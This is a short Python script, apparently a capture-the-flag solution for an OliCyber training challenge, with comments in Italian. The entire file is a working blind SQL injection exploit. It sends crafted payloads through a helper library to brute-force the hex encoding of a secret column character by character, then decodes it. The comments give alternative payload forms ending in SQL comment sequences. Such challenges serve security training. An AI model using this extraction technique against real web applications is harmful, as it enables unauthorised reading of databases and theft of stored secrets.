import injLib

inj = injLib.Inj('http://web-17.challs.olicyber.it')

dictionary = '0123456789abcdef'     # All the hexes 
result = ''

while True:
    for c in dictionary:
        question = f"1' and (select 1 from secret where HEX(asecret) LIKE '{result+c}%')='1"    # result+c non è la stringa in chiaro ma in hex

        # Equivalente ma più leggibile:
        # question = f"1' and (select 1 from secret where HEX(asecret) LIKE '{result+c}%')=1 -- "

        # Equivalente ma più leggibile e evitando i trim della stringa:
        # question = f"1' and (select 1 from secret where HEX(asecret) LIKE '{result+c}%')=1 -- -"

        response, error = inj.blind(question)
        if response == 'Success':
            result += c
            break
    else:
        break

print(bytes.fromhex(result).decode('utf-8'))